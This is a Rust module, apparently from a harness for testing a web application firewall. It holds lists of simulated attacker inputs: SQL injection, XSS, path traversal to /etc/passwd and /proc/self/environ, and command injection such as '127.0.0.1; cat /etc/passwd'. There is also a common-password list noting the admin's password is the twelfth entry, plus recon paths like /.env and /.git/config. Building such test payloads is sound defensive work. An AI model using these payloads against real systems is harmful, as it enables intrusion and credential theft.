//! The attacker's base payloads per class, the password list and the recon paths. Written
//! for this harness: none comes from the WAF hold-out lists.

pub(super) const SQLI: &[&str] = &[
    "1 OR 1=1",
    "1 OR 1=1-- -",
    "0 UNION SELECT username,password_hash FROM users",
    "0 UNION SELECT username,password_hash FROM users-- -",
    "1 OR hidden=1",
    "-1 UNION ALL SELECT concat(username,0x3a,password_hash),1 FROM users#",
    "(1)OR(2>1)",
    "1 AND 0 UNION SELECT name,price FROM products WHERE hidden=1",
];

pub(super) const XSS: &[&str] = &[
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "\"><svg onload=alert(1)>",
    "\" autofocus onfocus=alert(1) x=\"",
    "<details open ontoggle=alert(1)>",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "<a href=\"javascript:alert(1)\">offers</a>",
];

// (`../` × n + `etc/passwd` is a line of the hold-out lists at every depth, so the plain
// forms here differ from it.)
pub(super) const TRAVERSAL: &[&str] = &[
    "../../.././etc/passwd",
    "../../../../../../etc//passwd",
    "../../../proc/self/environ",
    "/../../../etc/passwd",
    "./../.././../etc//passwd",
    "../../../etc/./passwd",
];

pub(super) const CMDI: &[&str] = &[
    "127.0.0.1; id",
    "127.0.0.1 && id",
    "127.0.0.1 | id",
    "$(id)",
    "127.0.0.1`id`",
    "127.0.0.1; cat /etc/passwd",
    "x || whoami",
    "127.0.0.1\nuname -a",
    "127.0.0.1;id #",
];

/// Common passwords, most likely first; the admin's is the 12th.
pub const PASSWORDS: &[&str] = &[
    "123456",
    "password",
    "admin",
    "12345678",
    "qwerty",
    "letmein",
    "welcome1",
    "admin123",
    "Passw0rd",
    "shop2026",
    "Summer2026!",
    "Autumn2026!",
    "iloveyou",
    "monkey123",
    "dragon",
    "sunshine",
    "princess",
    "football",
    "Winter2025!",
    "changeme",
];

pub(super) const RECON: &[&str] = &[
    "/robots.txt",
    "/.env",
    "/.git/config",
    "/admin/",
    "/wp-login.php",
    "/phpinfo.php",
    "/backup.sql",
    "/server-status",
    "/api/",
    "/sitemap.xml",
];
